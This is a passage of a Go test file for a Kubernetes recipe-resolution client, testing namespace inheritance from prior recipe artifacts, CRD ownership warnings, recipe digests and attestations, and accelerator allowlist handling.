	if !strings.Contains(err.Error(), "carries Kustomize field") {
		t.Errorf("error = %v, want it to name the Kustomize fields on a Helm component", err)
	}
}

// TestResolveRecipe_InheritFromRechecksCRDOwnership covers manifest lists a
// prior artifact supplies after the builder checked CRD ownership: two
// components that each inherit the same CRD manifest are warned about, as a
// recipe that resolves with that conflict is. Not parallel: it reads the
// process-wide logger.
func TestResolveRecipe_InheritFromRechecksCRDOwnership(t *testing.T) {
	var logs bytes.Buffer
	previous := slog.Default()
	slog.SetDefault(slog.New(slog.NewTextHandler(&logs, &slog.HandlerOptions{Level: slog.LevelWarn})))
	t.Cleanup(func() { slog.SetDefault(previous) })

	client := inheritTestClient(t)
	baseline, err := client.ResolveRecipe(t.Context(), inheritTestRequest(""))
	if err != nil {
		t.Fatalf("baseline ResolveRecipe: %v", err)
	}
	var helm []string
	for _, c := range baseline.Components {
		if c.Kind == "Helm" {
			helm = append(helm, c.Name)
		}
		if len(helm) == 2 {
			break
		}
	}
	if len(helm) < 2 {
		t.Fatal("setup: baseline resolved fewer than two Helm components")
	}

	const crds = "components/agentgateway-crds/manifests/gateway-api-crds.yaml"
	doc := "kind: RecipeResult\napiVersion: aicr.run/v1\nmetadata:\n  version: test\ncomponentRefs:\n"
	for _, name := range helm {
		doc += "  - name: " + name + "\n    type: Helm\n    manifestFiles:\n      - " + crds + "\n"
	}
	prior := filepath.Join(t.TempDir(), "prior.yaml")
	if writeErr := os.WriteFile(prior, []byte(doc), 0o600); writeErr != nil {
		t.Fatalf("setup: write prior: %v", writeErr)
	}

	if strings.Contains(logs.String(), "is installed by both") {
		t.Fatalf("setup: the baseline already warns about CRD owners: %s", &logs)
	}
	if _, err = client.ResolveRecipe(t.Context(), inheritTestRequest(prior)); err != nil {
		t.Fatalf("ResolveRecipe: %v, want the inherited duplicate CRD owner accepted with a warning", err)
	}
	if got := strings.Count(logs.String(), "is installed by both"); got != 1 {
		t.Errorf("warnings = %q, want one naming the duplicate CRD owners, got %d", &logs, got)
	}
}

// The CRD ownership warning describes the recipe that is emitted, so it is
// issued once, after the prior artifact's manifest lists are applied.
func TestResolveRecipe_InheritFromWarnsOnCRDOwnersOnce(t *testing.T) {
	const crds = "components/agentgateway-crds/manifests/gateway-api-crds.yaml"
	ctx := t.Context()
	embedded := recipe.NewEmbeddedDataProvider(recipe.GetEmbeddedFS(), "")
	overlay, err := embedded.ReadFile(ctx, "overlays/eks-inference.yaml")
	if err != nil {
		t.Fatalf("setup: read eks-inference overlay: %v", err)
	}
	conflicting := strings.Replace(string(overlay), "  componentRefs: []",
		"  componentRefs:\n    - name: gateway-api-crds\n      type: Helm\n      manifestFiles:\n        - "+crds+"\n", 1)
	if conflicting == string(overlay) {
		t.Fatal("setup: eks-inference overlay no longer has an empty componentRefs list to extend")
	}
	registry, err := embedded.ReadFile(ctx, recipe.RegistryFileName)
	if err != nil {
		t.Fatalf("setup: read registry: %v", err)
	}
	dir := providertest.WriteDir(t, map[string][]byte{
		recipe.RegistryFileName:       registry,
		"overlays/eks-inference.yaml": []byte(conflicting),
	})

	criteria := func(t *testing.T) *aicr.Criteria {
		t.Helper()
		crit, critErr := recipe.BuildCriteriaWithRegistry(nil,
			recipe.WithServiceRegistry("eks"), recipe.WithIntentRegistry("inference"))
		if critErr != nil {
			t.Fatalf("setup: BuildCriteriaWithRegistry: %v", critErr)
		}
		return aicr.WrapCriteria(crit)
	}
	// Each entry point reaches the build and the inherit step on its own path.
	resolvers := []struct {
		name    string
		resolve func(*testing.T, *aicr.Client, string) error
	}{
		{"from request", func(t *testing.T, c *aicr.Client, prior string) error {
			_, resolveErr := c.ResolveRecipe(t.Context(),
				aicr.RecipeRequest{Service: "eks", Intent: "inference", InheritFrom: prior})
			return resolveErr
		}},
		{"from criteria", func(t *testing.T, c *aicr.Client, prior string) error {
			_, resolveErr := c.ResolveRecipeFromCriteriaWithOptions(t.Context(), criteria(t), aicr.WithInheritFrom(prior))
			return resolveErr
		}},
		{"from snapshot", func(t *testing.T, c *aicr.Client, prior string) error {
			_, resolveErr := c.ResolveRecipeFromSnapshotWithOptions(
				t.Context(), criteria(t), k8sVersionSnapshot(), aicr.WithInheritFrom(prior))
			return resolveErr
		}},
	}
	manifests := []struct {
		name string
		// priorManifest is what the prior artifact lists for gateway-api-crds.
		priorManifest string
		wantWarnings  int
	}{
		{"a duplicate that inheritance keeps", crds, 1},
		{"a duplicate that inheritance removes", "components/agentgateway/manifests/inference-gateway.yaml", 0},
	}
	type testCase struct {
		name          string
		resolve       func(*testing.T, *aicr.Client, string) error
		priorManifest string
		wantWarnings  int
	}
	tests := make([]testCase, 0, len(resolvers)*len(manifests))
	for _, r := range resolvers {
		for _, m := range manifests {
			tests = append(tests, testCase{r.name + ", " + m.name, r.resolve, m.priorManifest, m.wantWarnings})
		}
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			var logs bytes.Buffer
			previous := slog.Default()
			slog.SetDefault(slog.New(slog.NewTextHandler(&logs, &slog.HandlerOptions{Level: slog.LevelWarn})))
			t.Cleanup(func() { slog.SetDefault(previous) })

			client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.FilesystemSource(dir)))
			if err != nil {
				t.Fatalf("NewClient: %v", err)
			}
			t.Cleanup(func() { _ = client.Close() })

			prior := filepath.Join(t.TempDir(), "prior.yaml")
			doc := "kind: RecipeResult\napiVersion: aicr.run/v1\nmetadata:\n  version: test\ncomponentRefs:\n" +
				"  - name: gateway-api-crds\n    type: Helm\n    manifestFiles:\n      - " + tt.priorManifest + "\n"
			if writeErr := os.WriteFile(prior, []byte(doc), 0o600); writeErr != nil {
				t.Fatalf("setup: write prior: %v", writeErr)
			}

			if err = tt.resolve(t, client, prior); err != nil {
				t.Fatalf("resolve: %v", err)
			}
			if got := strings.Count(logs.String(), "is installed by both"); got != tt.wantWarnings {
				t.Errorf("CRD ownership warnings = %d, want %d: %s", got, tt.wantWarnings, &logs)
			}
		})
	}
}

// inheritTestCriteria is the criteria the option-taking resolvers resolve,
// which take a Criteria rather than a RecipeRequest. It states the three
// dimensions TestResolveRecipeFromSnapshot states: naming os as well would be
// covered on the criteria path but not on the snapshot one, where the
// os-specific chain's constraints fail against a K8s-version-only snapshot
// and the strict coverage post-condition then rejects the resolve.
func inheritTestCriteria(t *testing.T) *aicr.Criteria {
	t.Helper()
	crit, err := recipe.BuildCriteriaWithRegistry(nil,
		recipe.WithServiceRegistry("eks"),
		recipe.WithAcceleratorRegistry("h100"),
		recipe.WithIntentRegistry("training"),
	)
	if err != nil {
		t.Fatalf("BuildCriteriaWithRegistry: %v", err)
	}
	return aicr.WrapCriteria(crit)
}

// inheritOptionResolver names one of the two entry points that take
// RecipeResolveOption. Neither reads RecipeRequest.InheritFrom, and they are
// the only recipe paths the CLI and the HTTP server use, so WithInheritFrom
// has to be honored on both or the flag reaches nothing.
type inheritOptionResolver struct {
	name    string
	resolve func(*testing.T, *aicr.Client, ...aicr.RecipeResolveOption) (*aicr.RecipeResult, error)
}

func inheritOptionResolvers() []inheritOptionResolver {
	return []inheritOptionResolver{
		{
			name: "from criteria",
			resolve: func(t *testing.T, c *aicr.Client, opts ...aicr.RecipeResolveOption) (*aicr.RecipeResult, error) {
				t.Helper()
				return c.ResolveRecipeFromCriteriaWithOptions(t.Context(), inheritTestCriteria(t), opts...)
			},
		},
		{
			name: "from snapshot",
			resolve: func(t *testing.T, c *aicr.Client, opts ...aicr.RecipeResolveOption) (*aicr.RecipeResult, error) {
				t.Helper()
				return c.ResolveRecipeFromSnapshotWithOptions(
					t.Context(), inheritTestCriteria(t), k8sVersionSnapshot(), opts...)
			},
		},
	}
}

// TestResolveRecipeWithOptions_InheritFrom is TestResolveRecipe_InheritFrom for
// the option-taking resolvers: a prior artifact's namespace has to survive
// re-resolution there too, because that is the path every CLI and REST recipe
// generation actually takes (#2830).
func TestResolveRecipeWithOptions_InheritFrom(t *testing.T) {
	t.Parallel()

	const movedNamespace = "legacy-install-namespace"

	for _, tt := range inheritOptionResolvers() {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			client := inheritTestClient(t)

			// Baseline first, so the pinned component and the expected
			// namespaces come from the registry rather than being hardcoded
			// here — a registry edit cannot make the assertion vacuous.
			baseline, err := tt.resolve(t, client)
			if err != nil {
				t.Fatalf("baseline resolve: %v", err)
			}
			if len(baseline.Components) < 2 {
				t.Fatalf("baseline resolved %d components, need at least 2 to tell inherited from default",
					len(baseline.Components))
			}
			pinned := baseline.Components[0].Name
			other := baseline.Components[1].Name
			defaultNamespaces := namespacesOf(baseline)
			if defaultNamespaces[pinned] == movedNamespace {
				t.Fatalf("setup: %s already resolves to %q, so the test would assert nothing",
					pinned, movedNamespace)
			}
			want := namespacesOf(baseline)
			want[pinned] = movedNamespace

			prior := priorRecipe(t, filepath.Join(t.TempDir(), "prior.yaml"),
				map[string]string{pinned: movedNamespace})

			result, err := tt.resolve(t, client, aicr.WithInheritFrom(prior))
			if err != nil {
				t.Fatalf("resolve with WithInheritFrom: %v", err)
			}
			got := namespacesOf(result)
			if got[pinned] != movedNamespace {
				t.Errorf("%s namespace = %q, want the inherited %q", pinned, got[pinned], movedNamespace)
			}
			if got[other] != defaultNamespaces[other] {
				t.Errorf("%s namespace = %q, want the registry default %q",
					other, got[other], defaultNamespaces[other])
			}
			if !reflect.DeepEqual(got, want) {
				t.Errorf("namespaces = %v, want %v", got, want)
			}
		})
	}
}

// TestResolveRecipeWithOptions_InheritFromRejectsConfigMapURI keeps the
// fail-closed contract on the option path: cm:// is refused at the facade
// rather than reaching a loader that would try to contact a cluster for it.
func TestResolveRecipeWithOptions_InheritFromRejectsConfigMapURI(t *testing.T) {
	t.Parallel()

	for _, tt := range inheritOptionResolvers() {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			client := inheritTestClient(t)
			_, err := tt.resolve(t, client, aicr.WithInheritFrom("cm://gpu-operator/aicr-recipe"))
			if err == nil {
				t.Fatal("resolve = nil error, want rejection")
			}
			if errorstest.ReportedCode(err) != aicrerrors.ErrCodeInvalidRequest {
				t.Errorf("error = %v, want ErrCodeInvalidRequest", err)
			}
			if !strings.Contains(err.Error(), "does not support cm:// locations yet") {
				t.Errorf("error = %v, want the cm:// rejection", err)
			}
		})
	}
}

func TestResolveRecipeInheritNamespaceOnly(t *testing.T) {
	client := inheritTestClient(t)
	baseline, err := client.ResolveRecipe(t.Context(), inheritTestRequest(""))
	if err != nil {
		t.Fatal(err)
	}
	name := baseline.Components[0].Name
	baseRef := baseline.Resolved().GetComponentRef(name)
	prior := filepath.Join(t.TempDir(), "prior.yaml")
	doc := fmt.Sprintf(`kind: RecipeResult
apiVersion: aicr.run/v1
unknownLegacyField: tolerated
metadata:
  version: test
componentRefs:
  - name: %s
    type: Helm
    namespace: legacy-namespace
    chart: legacy-chart
    source: https://charts.invalid/prior
    version: 1.0.0
    manifestFiles: [legacy.yaml]
    preManifestFiles: [legacy-pre.yaml]
`, name)
	if err := os.WriteFile(prior, []byte(doc), 0o600); err != nil {
		t.Fatal(err)
	}

	assertResult := func(t *testing.T, result *aicr.RecipeResult, err error) {
		t.Helper()
		if err != nil {
			t.Fatal(err)
		}
		ref := result.Resolved().GetComponentRef(name)
		if ref.Namespace != "legacy-namespace" {
			t.Errorf("namespace = %q, want legacy-namespace", ref.Namespace)
		}
		if ref.Chart != baseRef.Chart || ref.Source != baseRef.Source || ref.Version != baseRef.Version ||
			!reflect.DeepEqual(ref.ManifestFiles, baseRef.ManifestFiles) ||
			!reflect.DeepEqual(ref.PreManifestFiles, baseRef.PreManifestFiles) ||
			!reflect.DeepEqual(ref.Overrides, baseRef.Overrides) {

			t.Errorf("namespace-only inheritance changed other resolved fields: got %+v, want fields from %+v", ref, baseRef)
		}
	}

	t.Run("request", func(t *testing.T) {
		req := inheritTestRequest(prior)
		req.Inherit = "namespace"
		result, resolveErr := client.ResolveRecipe(t.Context(), req)
		assertResult(t, result, resolveErr)
	})
	for _, resolver := range inheritOptionResolvers() {
		t.Run(resolver.name, func(t *testing.T) {
			result, resolveErr := resolver.resolve(t, client,
				aicr.WithInheritFrom(prior), aicr.WithInherit("namespace"))
			assertResult(t, result, resolveErr)
		})
	}
}

func TestResolveRecipeInheritNamespaceSkipsObjectNames(t *testing.T) {
	client := inheritTestClient(t)
	baseline, err := client.ResolveRecipe(t.Context(), inheritTestRequest(""))
	if err != nil {
		t.Fatal(err)
	}
	name := baseline.Components[0].Name
	baseRef := baseline.Resolved().GetComponentRef(name)
	dir := priorBundle(t, filepath.Join(t.TempDir(), "bundle"),
		map[string]string{name: "legacy-namespace"},
		map[string]map[string]any{name: {"fullnameOverride": "legacy-object-name"}})

	req := inheritTestRequest(dir)
	req.Inherit = "namespace"
	result, err := client.ResolveRecipe(t.Context(), req)
	if err != nil {
		t.Fatal(err)
	}
	ref := result.Resolved().GetComponentRef(name)
	if ref.Namespace != "legacy-namespace" || !reflect.DeepEqual(ref.Overrides, baseRef.Overrides) {
		t.Fatalf("namespace-only inheritance changed object names or lost the namespace: %+v", ref)
	}
}

func TestResolveRecipeInheritNamespaceIgnoresBundleValueMetadata(t *testing.T) {
	client := inheritTestClient(t)
	baseline, err := client.ResolveRecipe(t.Context(), inheritTestRequest(""))
	if err != nil {
		t.Fatal(err)
	}
	name := baseline.Components[0].Name
	dir := filepath.Join(t.TempDir(), "bundle")
	if mkErr := os.MkdirAll(dir, 0o750); mkErr != nil {
		t.Fatal(mkErr)
	}
	priorRecipe(t, filepath.Join(dir, "recipe.yaml"), map[string]string{name: "legacy-namespace"})
	if writeErr := os.WriteFile(filepath.Join(dir, bundleinfo.FileName), []byte("releases: [invalid"), 0o600); writeErr != nil {
		t.Fatal(writeErr)
	}

	req := inheritTestRequest(dir)
	req.Inherit = "namespace"
	result, err := client.ResolveRecipe(t.Context(), req)
	if err != nil {
		t.Fatalf("namespace-only inheritance read unusable bundle value metadata: %v", err)
	}
	if ref := result.Resolved().GetComponentRef(name); ref == nil || ref.Namespace != "legacy-namespace" {
		t.Fatalf("namespace was not inherited from recipe.yaml: %+v", ref)
	}
}

func TestResolveRecipeInheritSelectionRejects(t *testing.T) {
	client := inheritTestClient(t)
	tests := []struct {
		name   string
		source string
		mode   string
		want   string
	}{
		{"unknown mode", "missing.yaml", "namespaces", "invalid inherit mode"},
		{"namespace without source", "", "namespace", "requires --inherit-from"},
		{"all without source", "", "all", "requires --inherit-from"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			req := inheritTestRequest(tt.source)
			req.Inherit = tt.mode
			_, err := client.ResolveRecipe(t.Context(), req)
			if errorstest.ReportedCode(err) != aicrerrors.ErrCodeInvalidRequest ||
				!strings.Contains(err.Error(), tt.want) {

				t.Fatalf("error = %v, want INVALID_REQUEST containing %q", err, tt.want)
			}
		})
	}
}

// A recipe file saved by an earlier release loads exactly as it was written.
// Its digest and the subject of an attestation emitted for it are both the
// digest of that content, so evidence for the file is not stale against its
// own digest, and neither moves because a value was renamed since.
func TestLoadRecipe_EarlierReleaseFileIsUsedAsWritten(t *testing.T) {
	const saved = `kind: RecipeResult
apiVersion: aicr.run/v1
metadata:
  version: test
  appliedOverlays:
    - base
    - vr200-rke2-ubuntu-training
criteria:
  service: rke2
  accelerator: vr200
  os: ubuntu
  intent: training
componentRefs: []
`
	recipePath := filepath.Join(t.TempDir(), "recipe.yaml")
	if err := os.WriteFile(recipePath, []byte(saved), 0o600); err != nil {
		t.Fatalf("setup: write recipe: %v", err)
	}
	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = client.Close() })

	result, err := client.LoadRecipe(t.Context(), recipePath, "")
	if err != nil {
		t.Fatalf("LoadRecipe: %v", err)
	}
	loaded := result.Resolved()
	if got := string(loaded.Criteria.Accelerator); got != "vr200" {
		t.Errorf("loaded criteria.accelerator = %q, want the value the file holds", got)
	}
	if got := loaded.Metadata.AppliedOverlays[1]; got != "vr200-rke2-ubuntu-training" {
		t.Errorf("loaded appliedOverlays[1] = %q, want the name the file holds", got)
	}
	if _, deprecated := loaded.DeprecatedNotice(); !deprecated {
		t.Error("the loaded recipe does not report its earlier spellings")
	}

	digest, err := client.RecipeDigest(t.Context(), aicr.RecipeDigestOptions{Path: recipePath})
	if err != nil {
		t.Fatalf("RecipeDigest: %v", err)
	}
	// What an attestation for this recipe records as its subject.
	loadedYAML, err := serializer.MarshalYAMLDeterministic(loaded)
	if err != nil {
		t.Fatalf("marshal loaded recipe: %v", err)
	}
	attested, err := attestation.SubjectDigestV4(loadedYAML)
	if err != nil {
		t.Fatalf("SubjectDigestV4: %v", err)
	}
	if digest != attested {
		t.Errorf("RecipeDigest = %s, attestation subject = %s; they must agree for one file", digest, attested)
	}

	// Independent of the loader: the digest is that of the file as decoded,
	// with nothing renamed. This is what an earlier release computed for it.
	decoded, err := recipe.DecodeRecipeResult([]byte(saved), serializer.FormatYAML)
	if err != nil {
		t.Fatalf("DecodeRecipeResult: %v", err)
	}
	decodedYAML, err := serializer.MarshalYAMLDeterministic(decoded)
	if err != nil {
		t.Fatalf("marshal decoded recipe: %v", err)
	}
	fromFile, err := attestation.SubjectDigestV4(decodedYAML)
	if err != nil {
		t.Fatalf("SubjectDigestV4: %v", err)
	}
	if digest != fromFile {
		t.Errorf("RecipeDigest = %s, but the file as written digests to %s", digest, fromFile)
	}
	if !strings.Contains(string(decodedYAML), "accelerator: vr200") {
		t.Error("the decoded file does not hold the earlier value; the comparison above proves nothing")
	}
}

// A saved recipe whose tuning component omits its type and pads the earlier
// accelerator value keeps the digest the release before the rename computed
// for the same bytes. Loading fills in the type, so the value is pinned
// rather than derived from the file.
func TestRecipeDigest_EarlierReleaseFileWithComponent(t *testing.T) {
	const saved = `kind: RecipeResult
apiVersion: aicr.run/v1
metadata:
  version: test
  appliedOverlays:
    - base
    - vr200-rke2-ubuntu-training
criteria:
  service: rke2
  accelerator: vr200
  os: ubuntu
  intent: training
componentRefs:
  - name: nodewright-customizations
    namespace: nodewright
    manifestFiles:
      - components/nodewright-customizations/manifests/tuning-rke2.yaml
    overrides:
      accelerator: " VR200 "
      intent: multiNodeTraining
      service: rke2
`
	// `aicr evidence digest` on this file, built from the commit before the rename.
	const want = "448016ddd82f5cfa89f20ead2ce730593740292df3a46c777c5727dd09ce65f2"

	recipePath := filepath.Join(t.TempDir(), "recipe.yaml")
	if err := os.WriteFile(recipePath, []byte(saved), 0o600); err != nil {
		t.Fatalf("setup: write recipe: %v", err)
	}
	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = client.Close() })

	digest, err := client.RecipeDigest(t.Context(), aicr.RecipeDigestOptions{Path: recipePath})
	if err != nil {
		t.Fatalf("RecipeDigest: %v", err)
	}
	if digest != want {
		t.Errorf("RecipeDigest = %s, want %s", digest, want)
	}
}

// A Go caller can decode a recipe an earlier release wrote and adopt it, with
// an allowlist that still names the earlier accelerator value. The adopted
// recipe stays as the caller wrote it, and the allowlist admits it because
// the comparison reads both sides in the current spelling.
func TestAdoptRecipe_EarlierReleaseRecipeWithEarlierAllowList(t *testing.T) {
	decoded := &recipe.RecipeResult{
		Kind:       recipe.RecipeResultKind,
		APIVersion: "aicr.run/v1",
		Criteria: &recipe.Criteria{
			Service:     recipe.CriteriaServiceRKE2,
			Accelerator: "vr200",
			OS:          recipe.CriteriaOSUbuntu,
			Intent:      recipe.CriteriaIntentTraining,
		},
	}
	decoded.Metadata.AppliedOverlays = []string{"base", "vr200-rke2-ubuntu-training"}

	allow := &aicr.AllowLists{Accelerators: []string{"vr200"}}
	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()), aicr.WithAllowLists(allow))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = client.Close() })

	adopted, err := client.AdoptRecipe(t.Context(), decoded)
	if err != nil {
		t.Fatalf("AdoptRecipe: %v", err)
	}
	resolved := adopted.Resolved()
	if got := string(resolved.Criteria.Accelerator); got != "vr200" {
		t.Errorf("adopted criteria.accelerator = %q, want the value the caller gave", got)
	}
	if got := resolved.Metadata.AppliedOverlays[1]; got != "vr200-rke2-ubuntu-training" {
		t.Errorf("adopted appliedOverlays[1] = %q, want the name the caller gave", got)
	}
	if err := aicr.ToInternalAllowLists(allow).ValidateCriteria(resolved.Criteria); err != nil {
		t.Errorf("an allowlist naming the earlier value rejects the adopted recipe: %v", err)
	}
	current := &aicr.AllowLists{Accelerators: []string{"vera-rubin-nvl72"}}
	if err := aicr.ToInternalAllowLists(current).ValidateCriteria(resolved.Criteria); err != nil {
		t.Errorf("an allowlist naming the current value rejects the adopted recipe: %v", err)
	}
	other := &aicr.AllowLists{Accelerators: []string{"h100"}}
	if err := aicr.ToInternalAllowLists(other).ValidateCriteria(resolved.Criteria); err == nil {
		t.Error("an allowlist that names another accelerator admitted the recipe")
	}
}

// BundleComponents hands a caller the values to deploy. For the tuning
// component they carry the profile name the tuning package publishes, as a
// bundle does, while the recipe keeps the AICR accelerator value.
func TestBundleComponents_NodewrightTunedAccelerator(t *testing.T) {
	client, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = client.Close() })

	result, err := client.ResolveRecipeFromCriteria(t.Context(), &aicr.Criteria{
		Service: "rke2", Accelerator: "vera-rubin-nvl72", OS: "ubuntu", Intent: "training",
	})
	if err != nil {
		t.Fatalf("ResolveRecipeFromCriteria: %v", err)
	}
	components, err := client.BundleComponents(t.Context(), result)
	if err != nil {
		t.Fatalf("BundleComponents: %v", err)
	}
	found := false
	for _, component := range components {
		if component.Component.Name != "nodewright-customizations" {
			continue
		}
		found = true
		values := string(component.HelmValues)
		if !strings.Contains(values, "accelerator: vr200") || strings.Contains(values, "vera-rubin-nvl72") {
			t.Errorf("nodewright-customizations values do not carry the profile name nvidia-tuned publishes:\n%s", values)
		}
	}
	if !found {
		t.Fatal("the recipe has no nodewright-customizations component; the check above did not run")
	}
}

// TestResolveRecipe_InheritFromExtraDocumentWarnsOnce checks namespace
// inheritance, which decodes the prior recipe and then loads it.
func TestResolveRecipe_InheritFromExtraDocumentWarnsOnce(t *testing.T) {
	prior := filepath.Join(t.TempDir(), "prior.yaml")
	const content = `kind: RecipeResult
apiVersion: aicr.run/v1
componentRefs:
  - {name: gpu-operator, type: Helm, namespace: prior, chart: c, source: "https://charts.invalid/prior", version: 1.0.0}
---
kind: Other
`
	if err := os.WriteFile(prior, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
	logs := loggingtest.CaptureText(t, slog.LevelWarn)

	req := inheritTestRequest(prior)
	req.Inherit = "namespace"
	if _, err := inheritTestClient(t).ResolveRecipe(t.Context(), req); err != nil {
		t.Fatalf("ResolveRecipe() error = %v", err)
	}
	if got := strings.Count(logs.String(), `msg="reading only the first document`); got != 1 {
		t.Errorf("warned %d times, want once; logs: %s", got, logs.String())
	}
}
